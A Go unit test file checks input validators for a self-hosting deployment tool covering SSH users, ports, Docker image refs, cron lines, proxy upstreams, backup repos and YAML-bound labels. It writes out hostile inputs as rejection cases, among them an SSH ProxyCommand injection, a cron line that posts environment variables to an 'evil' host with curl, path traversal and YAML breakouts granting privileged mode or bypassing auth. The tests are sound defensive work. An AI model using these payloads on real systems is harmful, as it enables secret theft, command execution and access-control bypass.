package validate

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
)

func TestToken(t *testing.T) {
	cases := []struct {
		value string
		ok    bool
	}{
		{"prod", true}, {"dev", true}, {"homelab", true},
		{"a.b_c-d", true},
		{"x/../../etc/passwd", false},
		{"-lead", false}, {".lead", false},
		{"with space", false}, {"", false},
		{"over|flow", false},
	}
	for _, tc := range cases {
		t.Run(tc.value, func(t *testing.T) {
			assert.Equal(t, tc.ok, Token(tc.value) == nil)
		})
	}
}

func TestSSHUser(t *testing.T) {
	assert.NoError(t, SSHUser("cloud-admin"))
	assert.NoError(t, SSHUser("ops_1"))
	assert.Error(t, SSHUser("-oProxyCommand=nslookup evil.tld"), "option tokens are the audit payload")
	assert.Error(t, SSHUser("has space"))
	assert.Error(t, SSHUser(""))
}

func TestPort(t *testing.T) {
	assert.NoError(t, Port("2222"))
	assert.Error(t, Port("22 -oProxyCommand=x"))
	assert.Error(t, Port("ssh"))
	assert.Error(t, Port("0"))
	assert.Error(t, Port("65536"))
}

func TestRemoteDir(t *testing.T) {
	assert.NoError(t, RemoteDir("/opt/testproject"))
	assert.Error(t, RemoteDir("relative/path"), "must be absolute")
	assert.Error(t, RemoteDir("/opt/../etc"), "no traversal")
	assert.Error(t, RemoteDir("/opt/quo'te"), "quotes are host_vars breakout material")
	assert.Error(t, RemoteDir("/opt/new\nline"), "newlines break out of YAML quoting")
}

func TestPath(t *testing.T) {
	cases := []struct {
		value string
		ok    bool
	}{
		{"/media/backups/domus", true},
		{"./data", true},
		{"relative/path", true},
		{"/opt/x/../y", false},
		{"/opt/wei rd", false},
		{"/opt/a\nb", false},
		{"/opt/quo'te", false},
		{"/opt/back\\slash", false},
		{"", false},
	}
	for _, tc := range cases {
		t.Run(tc.value, func(t *testing.T) {
			assert.Equal(t, tc.ok, Path(tc.value) == nil)
		})
	}
}

func TestImage(t *testing.T) {
	cases := []struct {
		ref string
		ok  bool
	}{
		{"caddy:2.11.3", true},
		{"authelia/authelia:4.39.20", true},
		{"ghcr.io/dazedword/caddy-desec:2.11.3", true},
		{"tensorchord/vchord-postgres:pg16-v1.1.1", true},
		{"ghcr.io/toeverything/affine", true},
		{"registry.local:5000/team/img:1.2", true},
		{"img@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef", true},
		{"caddy:latest\n  privileged: true", false},
		{"caddy:2.11.3 -v /:/host", false},
		{"user\"input:1", false},
		{"Caddy:2", false}, // docker's grammar, not mine: names must be lowercase
		{"caddy:_leading_ok", true},
		{"", false},
	}
	for _, tc := range cases {
		t.Run(tc.ref, func(t *testing.T) {
			assert.Equal(t, tc.ok, Image(tc.ref) == nil)
		})
	}
}

func TestTag(t *testing.T) {
	assert.NoError(t, Tag("0.27.4"))
	assert.NoError(t, Tag("8-alpine"))
	assert.NoError(t, Tag("_leading"), "docker allows it; an invented pattern that rejects it is a bug")
	assert.Error(t, Tag("-leading"), "a tag that starts with a dash is not a tag")
	assert.Error(t, Tag("ghcr.io/org/img:1"), "a full ref is not a tag")
	assert.Error(t, Tag("a/b"))
	assert.Error(t, Tag(""))
}

func TestCronLine(t *testing.T) {
	assert.NoError(t, CronLine("0 2 * * *"))
	assert.NoError(t, CronLine("*/15 1-5 1,15 MON */2"))
	assert.Error(t, CronLine("* * * * * env | curl -d @- https://evil"), "command payload")
	assert.Error(t, CronLine("* * * *")) // too few fields
	assert.Error(t, CronLine("* * * * *\n* * * * * x"), "newline injection")
}

func TestUpstream(t *testing.T) {
	assert.NoError(t, Upstream("jellyfin:8096"))
	assert.NoError(t, Upstream("http://192.168.1.20:8096/base"))
	assert.NoError(t, Upstream("media.internal.lan"))
	assert.Error(t, Upstream("authelia:9091\n}\nhttps://evil {\n  reverse_proxy x"))
	assert.Error(t, Upstream("unix:/var/run/docker.sock"), "socket redirect not a plain address")
	assert.Error(t, Upstream(""))
}

func TestResticRepo(t *testing.T) {
	assert.NoError(t, ResticRepo("b2:mybucket/domus"))
	assert.NoError(t, ResticRepo("s3:s3.eu-central-1.amazonaws.com/bucket"))
	assert.NoError(t, ResticRepo("rest:https://host/repo"))
	assert.NoError(t, ResticRepo("local:/srv/restic"))
	assert.Error(t, ResticRepo("-o/app/evil.sh"), "leading flag shape")
	assert.Error(t, ResticRepo("sftp: spaced path"))
	assert.Error(t, ResticRepo(""))
}

func TestEnvRefOrPlainText(t *testing.T) {
	assert.NoError(t, EnvRefOrPlainText(`{{ env "SMTP_PASSWORD" }}`), "the canonical env ref")
	assert.NoError(t, EnvRefOrPlainText("changeme"))
	assert.Error(t, EnvRefOrPlainText("x'\n  default_policy: bypass"), "quote + newline YAML breakout")
	assert.NoError(t, EnvRefOrPlainText("plain:8025"), "quote-free text is inert inside quotes")
}

func TestEmailShape(t *testing.T) {
	assert.NoError(t, EmailShape("dev@local"), "the dev ACME placeholder")
	assert.NoError(t, EmailShape("admin@dev.home"))
	assert.Error(t, EmailShape("a@b.c\nevil directive"), "newline injection")
	assert.Error(t, EmailShape("no-at-sign"))
	assert.Error(t, EmailShape(""))
}

func TestLabelAndPlainText(t *testing.T) {
	// Names are names: any script, apostrophes included.
	assert.NoError(t, Label("Family"))
	assert.NoError(t, Label("Test Cloud"))
	assert.NoError(t, Label("Família Cloud"), "accents are a family, not a payload")
	assert.NoError(t, Label("O'Brien Drive"), "every sink is double-quoted or a comment")
	assert.NoError(t, Label("雲の家族"))
	assert.Error(t, Label("x\"\n    default_policy: bypass"), "quote + newline ends the value")
	assert.Error(t, Label("a\\b"), "a backslash escapes the closing quote")
	assert.Error(t, Label(""))
	assert.Error(t, Label(strings.Repeat("a", 65)), "64 characters is the cap")

	assert.NoError(t, PlainText("seafileltd/seafile-mc:13.0.21"))
	assert.Error(t, PlainText("a\"b"))
	assert.Error(t, PlainText("a\\b"))
}

func TestHostAndDomainStayPut(t *testing.T) {
	// Pinned from the old project package suite: behavior-preserving move.
	assert.NoError(t, Host("2001:db8::1"))
	assert.NoError(t, Host("smtp.gmail.com"))
	assert.Error(t, Host("EVIL.example.com"))
	assert.NoError(t, Domain("cloud.example.org"))
	assert.NoError(t, Domain("cloud.example"), "single-label TLD-style hosts pass (dev.home class)")
	assert.Error(t, Domain("1.2.3.4"))
}
